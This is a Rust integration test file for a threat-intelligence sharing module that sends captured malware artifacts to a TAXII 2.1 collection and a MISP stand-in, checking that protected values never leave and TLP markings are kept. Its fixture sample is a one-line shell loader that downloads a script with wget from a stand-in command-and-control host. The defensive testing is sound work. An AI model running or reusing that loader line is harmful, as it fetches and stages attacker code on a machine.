//! Shared artifacts pushed to a partner: to a TAXII 2.1 collection (the server of
//! `rsh-publish`, behind a local TLS listener) and to a MISP stand-in. Nothing protected
//! leaves, the marking goes with it, a refusal is not reported as a share. Invented values.

use super::common;
use super::json_server::{self, JsonServer, Request};

use std::path::PathBuf;
use std::sync::{Arc, Mutex};

use bytes::Bytes;
use common::{Harness, Resp, START, relaxed};
use http::{Method, StatusCode};
use parking_lot::RwLock;
use rsh_api::deploy::{CtiConnector, DeployConfig};
use rsh_api::modules::artifacts::zip::read_encrypted;
use rsh_api::modules::artifacts::{
    ArrivalKind, Artifact, ArtifactAnalysis, ArtifactCatalog, ArtifactIndicator, CtiSink,
    DetonationState, MemoryArtifactCatalog, MemorySampleVault, SampleVault, ShareDestination,
    ShareSettings, StoredArtifact, Tlp,
};
use rsh_api::modules::sharing::model::AllowEntry;
use rsh_api::modules::sharing::net::Cidr;
use rsh_api::modules::sharing::opsec::{OpsecInventory, OpsecSnapshot, StaticOpsecInventory};
use rsh_api::store::Repository;
use rsh_core::{Sha256Digest, Timestamp};
use rsh_publish::format::stix::validate_bundle;
use rsh_publish::taxii::{
    ApiRootConfig, CollectionConfig, MemoryStore, TaxiiConfig, TaxiiHttpRequest, TaxiiWriteConfig,
    TokenAuth, TokenAuthConfig, TokenPrincipalConfig, handle_request,
};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use uuid::Uuid;

const SAMPLE: &[u8] =
    b"#!/bin/sh\n# a captured loader\ncd /tmp && wget http://c2.bad-actor.zz/x.sh\n";
const COLLECTION: Uuid = Uuid::from_u128(0x91a7_b528_80eb_42ed_a74d_c6fb_d5a2_6116);
const TOKEN: &str = "partner-token";

/// What must never reach a partner: the decoy's address and name, an internal address and
/// name, an allow-listed name, and who shared it and why.
const NEVER: &[&str] = &[
    "192.5.6.7",
    "branch-printer-decoy",
    "10.1.2.3",
    "files.corp",
    "cdn.allowed-host.zz",
    "a-password-hash",
    "victim@mail.zz",
    "user:ivy",
    "Seen on the store network",
    "IR-7",
];

fn at(secs: i64) -> Timestamp {
    Timestamp::from_unix_seconds(START as i64 + secs).unwrap()
}

fn indicator(kind: &str, value: &str) -> ArtifactIndicator {
    ArtifactIndicator {
        kind: kind.into(),
        value: value.into(),
        qualifier: (kind == "hash").then(|| "md5".to_owned()),
        count: 1,
    }
}

fn artifact(sha: Sha256Digest) -> StoredArtifact {
    let hex = sha.to_hex();
    StoredArtifact {
        artifact: Artifact {
            sha256: sha,
            sha1: hex[..40].to_owned(),
            md5: hex[..32].to_owned(),
            size: SAMPLE.len() as u64,
            tlsh: None,
            file_type: "script:sh".into(),
            mime: None,
            names: vec!["x.sh".into(), "from-branch-printer-decoy.sh".into()],
            family: Some("loaderx".into()),
            family_confidence: None,
            capabilities: vec!["downloader".into()],
            detonation: DetonationState::NotSubmitted,
            verdict: None,
            first_seen: at(-600),
            last_seen: at(-500),
            sightings: 2,
            decoys: vec![],
            source_ips: vec!["203.0.114.5".parse().unwrap()],
            channels: vec![ArrivalKind::FetchAttempt],
            tags: vec![],
            sample_held: true,
        },
        analysis: Some(ArtifactAnalysis {
            analyser: "rsh-malware 0.1.0".into(),
            rules_version: "test".into(),
            layers: vec![],
            indicators: vec![
                indicator("ipv4", "203.0.114.9"),
                indicator("domain", "c2.bad-actor.zz"),
                indicator("url", "http://c2.bad-actor.zz/x.sh"),
                indicator("ipv4", "192.5.6.7"),
                indicator("url", "http://192.5.6.7/beacon"),
                indicator("ipv4", "10.1.2.3"),
                indicator("domain", "files.corp"),
                indicator("domain", "cdn.allowed-host.zz"),
                indicator("hash", "a-password-hash"),
                indicator("email", "victim@mail.zz"),
            ],
            credentials: vec![],
            persistence: vec![],
            next_stages: vec![],
            capabilities: vec![],
            signatures: vec![],
            family: None,
            findings: vec![],
            limits_hit: vec![],
        }),
        sandbox: None,
        recent_sightings: vec![],
    }
}

struct Dir(PathBuf);

impl Dir {
    fn new(name: &str) -> Self {
        let p = PathBuf::from(env!("CARGO_TARGET_TMPDIR"))
            .join(format!("cti-{}-{name}", std::process::id()));
        std::fs::create_dir_all(&p).unwrap();
        Self(p)
    }

    fn write(&self, file: &str, text: &str) -> PathBuf {
        let p = self.0.join(file);
        std::fs::write(&p, text).unwrap();
        p
    }
}

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn partner(id: &str, kind: &str) -> ShareDestination {
    ShareDestination {
        id: id.into(),
        name: id.into(),
        kind: kind.into(),
        approved_by: "user:ciso".into(),
        approved_at: at(-86_400),
        reference: "SHARE-1".into(),
        allows_samples: true,
        max_tlp: Tlp::Red,
    }
}

struct Fx {
    h: Harness,
    sample: Sha256Digest,
}

/// The configuration's connectors in a running application, the guard given to them.
async fn setup(config: DeployConfig) -> Fx {
    let catalog = Arc::new(MemoryArtifactCatalog::new(10));
    let vault = Arc::new(MemorySampleVault::new(1 << 20));
    let sample = vault.put(Bytes::from_static(SAMPLE)).unwrap();
    catalog.upsert(artifact(sample)).await.unwrap();
    let opsec = Arc::new(StaticOpsecInventory(RwLock::new(OpsecSnapshot {
        networks: vec![Cidr::host("192.5.6.7".parse().unwrap())],
        strings: vec!["branch-printer-decoy".into()],
        internal_suffixes: vec![],
    })));
    let cti = Arc::new(config.cti.build(&config.sharing).unwrap().unwrap());
    let (c, v, s, settings, sink) = (catalog, vault, opsec, config.sharing.clone(), cti.clone());
    let h = Harness::build(relaxed(), move |b| {
        b.with_port::<dyn ArtifactCatalog>(c)
            .with_port::<dyn SampleVault>(v)
            .with_port::<dyn OpsecInventory>(s)
            .with_port::<ShareSettings>(Arc::new(settings))
            .with_port::<dyn CtiSink>(sink)
    })
    .await;
    cti.protect(
        h.app.port::<dyn OpsecInventory>().unwrap(),
        h.app.port::<dyn Repository<AllowEntry>>().unwrap(),
    );
    let pat = h.token("pat", &["intel"]);
    let r = h
        .call(
            Method::POST,
            "/api/v1/allow-list",
            Some(&pat),
            Some(
                json!({"category": "content_delivery", "kind": "domain", "value": "allowed-host.zz",
                        "note": "a shared CDN"}),
            ),
        )
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text());
    Fx { h, sample }
}

async fn share(fx: &Fx, partner: &str, tlp: &str, sample: bool) -> Resp {
    let ivy = fx.h.token("ivy", &["intel"]);
    let base = format!("/api/v1/artifacts/{}", fx.sample.to_hex());
    let etag = fx.h.get(&base, &ivy).await.etag();
    fx.h.call_with(
        Method::POST,
        &format!("{base}/share"),
        Some(&ivy),
        Some(
            json!({"destination": partner, "reason": "Seen on the store network",
                    "tlp": tlp, "include_sample": sample, "case_id": "IR-7"}),
        ),
        &[("if-match", &etag)],
    )
    .await
}

fn config(dir: &Dir, server: &JsonServer, partner_kind: &str, samples: bool) -> DeployConfig {
    let mut c = DeployConfig::default();
    c.dev.memory_stores = true;
    c.sharing = ShareSettings {
        destinations: vec![partner("partner", partner_kind)],
    };
    c.cti.producer_name = Some("Example CERT".into());
    c.cti.connectors = vec![CtiConnector {
        destination: "partner".into(),
        url: if partner_kind == "taxii" {
            server.url(&format!("/intel/collections/{COLLECTION}/objects/"))
        } else {
            server.url("/")
        },
        token_file: Some(dir.write("token", &format!("{TOKEN}\n"))),
        ca_file: Some(dir.write("ca.pem", &server.pem)),
        send_samples: samples,
        ..CtiConnector::default()
    }];
    c.validate().unwrap();
    c
}

/// `rsh-publish`'s TAXII server with one writable collection.
async fn taxii_server() -> JsonServer {
    let cfg = TaxiiConfig {
        discovery_path: "/taxii2/".into(),
        public_base_url: None,
        title: "Partner".into(),
        description: None,
        contact: None,
        api_roots: vec![ApiRootConfig {
            name: "intel".into(),
            title: "Intel".into(),
            description: None,
            collections: vec![CollectionConfig {
                id: COLLECTION,
                title: "Inbox".into(),
                description: None,
                can_read: true,
            }],
        }],
        default_root: None,
        default_page_size: 100,
        max_page_size: 1000,
        max_content_length: 10 << 20,
    };
    let auth = TokenAuth::new(&TokenAuthConfig {
        realm: "partner".into(),
        principals: vec![TokenPrincipalConfig {
            name: "sender".into(),
            token_sha256: hex::encode(Sha256::digest(TOKEN)),
            read: vec!["*".into()],
            write: vec!["*".into()],
        }],
    })
    .unwrap();
    let store = Mutex::new(MemoryStore::new());
    json_server::serve(Arc::new(move |r: &Request| {
        let header = |n: &str| Some(r.header(n)).filter(|v| !v.is_empty());
        let answer = handle_request(
            &cfg,
            &TaxiiWriteConfig::default(),
            &mut *store.lock().unwrap(),
            &auth,
            &TaxiiHttpRequest {
                method: &r.method,
                path: &r.target,
                query: "",
                accept: header("accept"),
                content_type: header("content-type"),
                authorization: header("authorization"),
                body: &r.body,
            },
            rsh_publish::timestamp::Timestamp::from_unix_millis(START as i64 * 1000),
        );
        (answer.status, answer.body)
    }))
    .await
}

fn objects<'a>(envelope: &'a Value, kind: &str) -> Vec<&'a Value> {
    envelope["objects"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|o| o["type"] == kind)
        .collect()
}

fn nothing_protected(body: &[u8]) {
    let text = String::from_utf8_lossy(body);
    for value in NEVER {
        assert!(!text.contains(value), "{value} left: {text}");
    }
}

#[tokio::test]
async fn a_share_reaches_a_taxii_collection_without_anything_protected() {
    let server = taxii_server().await;
    let dir = Dir::new("taxii");
    let fx = setup(config(&dir, &server, "taxii", false)).await;

    let r = share(&fx, "partner", "amber", false).await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    let reference = r.json["remote_reference"].as_str().unwrap();
    assert!(reference.starts_with("taxii:"), "{reference}");
    let sent = server.take();
    assert_eq!(sent.len(), 1);
    assert_eq!(
        sent[0].header("content-type"),
        "application/taxii+json;version=2.1"
    );
    nothing_protected(&sent[0].body);
    let envelope: Value = serde_json::from_slice(&sent[0].body).unwrap();
    let bundle = json!({"type": "bundle", "id": format!("bundle--{COLLECTION}"),
                        "objects": envelope["objects"]});
    // The validator knows the types `rsh-publish` renders: markings and groupings are not
    // among them, everything else must be clean.
    let violations: Vec<_> = validate_bundle(bundle.to_string().as_bytes())
        .into_iter()
        .filter(|v| {
            !(v.problem == "unexpected object type"
                && (v.object.starts_with("marking-definition--")
                    || v.object.starts_with("grouping--")))
        })
        .collect();
    assert!(violations.is_empty(), "{violations:?}");
    let marking = objects(&envelope, "marking-definition");
    assert_eq!(
        marking[0]["id"],
        "marking-definition--f88d31f6-486f-44da-b317-01333bde0b82"
    );
    let patterns: Vec<&str> = objects(&envelope, "indicator")
        .iter()
        .map(|i| i["pattern"].as_str().unwrap())
        .collect();
    assert_eq!(patterns.len(), 4, "{patterns:?}");
    assert!(patterns[0].contains(&fx.sample.to_hex()), "{patterns:?}");
    assert!(patterns.contains(&"[ipv4-addr:value = '203.0.114.9']"));
    assert!(patterns.contains(&"[domain-name:value = 'c2.bad-actor.zz']"));
    let file = objects(&envelope, "file")[0];
    assert_eq!(file["name"], "x.sh");
    assert_eq!(file["hashes"]["SHA-256"], fx.sample.to_hex());
    assert!(objects(&envelope, "artifact").is_empty());
    // Every object but the marking carries it.
    for o in envelope["objects"].as_array().unwrap() {
        if o["type"] != "marking-definition" {
            assert_eq!(o["object_marking_refs"][0], marking[0]["id"], "{o}");
        }
    }

    // AMBER+STRICT has no marking among the specification's four: refused until one is named.
    let r = share(&fx, "partner", "amber_strict", false).await;
    assert_eq!(r.status, StatusCode::UNPROCESSABLE_ENTITY, "{}", r.text());
    // Samples are not sent unless the connector is told to.
    let r = share(&fx, "partner", "amber", true).await;
    assert_eq!(r.status, StatusCode::UNPROCESSABLE_ENTITY, "{}", r.text());
    assert!(server.take().is_empty());
}

#[tokio::test]
async fn a_sample_goes_only_when_both_sides_say_so_and_a_named_strict_marking_is_used() {
    let server = taxii_server().await;
    let dir = Dir::new("samples");
    let mut c = config(&dir, &server, "taxii", true);
    let strict = "marking-definition--826578e1-40ad-459f-bc73-ede076f81f37";
    c.cti.connectors[0].amber_strict_marking = Some(strict.into());
    let fx = setup(c).await;
    let r = share(&fx, "partner", "amber_strict", true).await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    let sent = server.take();
    let envelope: Value = serde_json::from_slice(&sent[0].body).unwrap();
    assert_eq!(
        objects(&envelope, "identity")[0]["object_marking_refs"][0],
        strict
    );
    let artifact = objects(&envelope, "artifact")[0];
    assert_eq!(artifact["decryption_key"], "infected");
    let archive = base64::Engine::decode(
        &base64::engine::general_purpose::STANDARD,
        artifact["payload_bin"].as_str().unwrap(),
    )
    .unwrap();
    assert_eq!(read_encrypted(&archive, "infected").unwrap()[0].1, SAMPLE);
}

#[tokio::test]
async fn a_misp_partner_gets_an_event_and_its_refusals_are_not_shares() {
    let answers = Arc::new(Mutex::new(vec![500u16, 403]));
    let status = answers.clone();
    let server = json_server::serve(Arc::new(move |r: &Request| {
        match status.lock().unwrap().pop() {
            Some(code) => (code, b"{\"message\":\"no\"}".to_vec()),
            None => {
                let sent: Value = serde_json::from_slice(&r.body).unwrap();
                let event = json!({"Event": {"id": "4", "uuid": sent["Event"]["uuid"]}});
                (200, event.to_string().into_bytes())
            }
        }
    }))
    .await;
    let dir = Dir::new("misp");
    let fx = setup(config(&dir, &server, "misp", false)).await;

    let r = share(&fx, "partner", "green", false).await;
    assert_eq!(r.status, StatusCode::UNPROCESSABLE_ENTITY, "{}", r.text());
    let r = share(&fx, "partner", "green", false).await;
    assert_eq!(r.status, StatusCode::SERVICE_UNAVAILABLE, "{}", r.text());
    server.take();
    let r = share(&fx, "partner", "amber_strict", false).await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    assert!(
        r.json["remote_reference"]
            .as_str()
            .unwrap()
            .starts_with("misp:")
    );

    let sent = server.take();
    assert_eq!(sent[0].target, "/events/add");
    assert_eq!(sent[0].header("authorization"), TOKEN);
    nothing_protected(&sent[0].body);
    let event: Value = serde_json::from_slice(&sent[0].body).unwrap();
    let event = &event["Event"];
    assert_eq!(event["Tag"][0]["name"], "tlp:amber+strict");
    assert_eq!(event["distribution"], "0");
    assert_eq!(event["published"], false);
    let values: Vec<(&str, &str, bool)> = event["Attribute"]
        .as_array()
        .unwrap()
        .iter()
        .map(|a| {
            (
                a["type"].as_str().unwrap(),
                a["value"].as_str().unwrap(),
                a["to_ids"].as_bool().unwrap(),
            )
        })
        .collect();
    assert!(
        values.contains(&("sha256", &fx.sample.to_hex(), true)),
        "{values:?}"
    );
    assert!(values.contains(&("filename", "x.sh", false)), "{values:?}");
    assert!(
        values.contains(&("ip-dst", "203.0.114.9", false)),
        "{values:?}"
    );
    // Refused shares were not recorded as shares.
    let ivy = fx.h.token("ivy", &["intel"]);
    let page =
        fx.h.get(&format!("/api/v1/artifacts/{}", fx.sample.to_hex()), &ivy)
            .await;
    assert_eq!(page.json["shares"].as_array().unwrap().len(), 1);
}

#[test]
fn a_connector_must_name_a_partner_and_how_to_reach_them() {
    let base = || {
        let mut c = DeployConfig::default();
        c.dev.memory_stores = true;
        c.sharing = ShareSettings {
            destinations: vec![partner("m", "misp"), partner("o", "opencti")],
        };
        c.cti.producer_name = Some("Example CERT".into());
        c.cti.connectors = vec![CtiConnector {
            destination: "m".into(),
            url: "https://misp.example.test/".into(),
            token_file: Some("/nonexistent".into()),
            ..CtiConnector::default()
        }];
        c
    };
    base().validate().unwrap();
    // The credential is read when the connector is built.
    assert!(base().cti.build(&base().sharing).is_err());
    type Change = fn(&mut DeployConfig);
    let changes: [Change; 9] = [
        |c| c.cti.producer_name = None,
        |c| c.cti.connectors[0].destination = "nobody".into(),
        |c| c.cti.connectors[0].destination = "o".into(),
        |c| c.cti.connectors[0].url = "http://misp.example.test/".into(),
        |c| c.cti.connectors[0].token_file = None,
        |c| c.cti.connectors[0].basic_file = Some("/x".into()),
        |c| c.cti.connectors[0].distribution = Some(4),
        |c| {
            let again = c.cti.connectors[0].clone();
            c.cti.connectors.push(again);
        },
        |c| c.sharing.destinations[0].kind = "taxii".into(),
    ];
    for (i, change) in changes.iter().enumerate() {
        let mut c = base();
        change(&mut c);
        assert!(c.validate().is_err(), "change {i}");
    }
    assert!(
        DeployConfig::default()
            .cti
            .build(&ShareSettings::default())
            .unwrap()
            .is_none()
    );
}
